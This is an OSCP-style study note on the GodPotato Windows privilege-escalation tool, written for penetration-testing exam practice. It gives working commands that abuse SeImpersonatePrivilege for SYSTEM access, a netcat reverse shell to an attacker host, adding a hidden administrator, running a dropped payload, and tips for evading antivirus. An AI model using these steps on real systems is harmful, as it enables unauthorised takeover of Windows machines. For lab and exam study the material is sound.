---
tags: [oscp, privesc, windows, potato, godpotato]
aliases: [GodPotato]
---

# :LiZap: GodPotato

Back to [[00 - Which Potato to Use]]

> [!success] The modern catch-all
> Widest coverage of any potato: **Windows 8 → 11 and Server 2012 → 2022**. When PrintSpoofer fails or you're unsure, GodPotato is the safest single choice.

## When to use
- `SeImpersonatePrivilege` (or `SeAssignPrimaryTokenPrivilege`) Enabled.
- Any modern Windows where JuicyPotato is patched and PrintSpoofer's Spooler is off.
- You want **one tool** that "just works" across versions.

## Mechanism (one line)
Abuses a DCOM/RPC OXID resolver trick to obtain and impersonate a SYSTEM token — independent of the Print Spooler.

## :LiDownload: What to download
Pick the build matching the target's **.NET Framework**:
- `GodPotato-NET4.exe` — .NET 4.x (most common)
- `GodPotato-NET35.exe` — .NET 3.5
- `GodPotato-NET2.exe` — .NET 2.0 (older boxes)

Check installed .NET:
```cmd
dir %WINDIR%\Microsoft.NET\Framework\
reg query "HKLM\SOFTWARE\Microsoft\NET Framework Setup\NDP" /s | findstr /i version
```

## :LiListOrdered: Step-by-step

### 1. Test it works (prove SYSTEM)
```cmd
GodPotato-NET4.exe -cmd "cmd /c whoami"

:: expect: nt authority\system
```

### 2a. Reverse shell
On Kali: `nc -lvnp 443`
```cmd
GodPotato-NET4.exe -cmd "cmd /c C:\Windows\Temp\nc.exe <KALI> 443 -e cmd.exe"
```

### 2b. Add admin user (no nc needed)
```cmd
GodPotato-NET4.exe -cmd "cmd /c net localgroup administrators <user> /add"
```

### 2c. Run a dropped payload
```cmd
GodPotato-NET4.exe -cmd "cmd /c C:\Windows\Temp\shell.exe"
```

## :LiTriangleAlert: Common errors & fixes

> [!bug] `Unhandled Exception: System.IO.FileNotFoundException ... mscoree` / won't launch
> Wrong .NET build. Try `GodPotato-NET2.exe` / `-NET35`. Confirm installed .NET (above).

> [!bug] `[!] Find valid CLSID` loops / hangs
> Rare for GodPotato (it auto-selects). If it stalls, the box may be heavily patched/hardened — switch to [[RottenPotato and EfsPotato|EfsPotato]] (EFS-RPC) or [[PrintSpoofer]] if Spooler is up.

> [!bug] Runs as SYSTEM in test but reverse shell doesn't connect
> Same checklist as PrintSpoofer: Kali IP/port, listener up, outbound firewall, full `nc.exe` path. Fall back to **add-admin** (2b).

> [!bug] `Access is denied` creating the pipe
> Your privilege may be **Disabled** not **Enabled**. Re-check `whoami /priv`. Some contexts need you to re-spawn the shell to enable it.

> [!bug] AV eats the binary
> Rename it, or recompile from source. On the exam, Defender may be off; if not, host the exe and run from a less-watched path like `C:\Windows\Temp\`.

## :LiRefreshCw: Fallback order
GodPotato is already the broad fallback. If it fails: [[PrintSpoofer]] (if Spooler on) → [[RottenPotato and EfsPotato|EfsPotato]] → [[JuicyPotato]] (only if old build) → [[RoguePotato]].

## :LiLibrary: References
- GodPotato (BeichenDream): `https://github.com/BeichenDream/GodPotato`
- Precompiled releases: on the repo's *Releases* page
- netcat for Windows: `https://github.com/int0x33/nc.exe/`
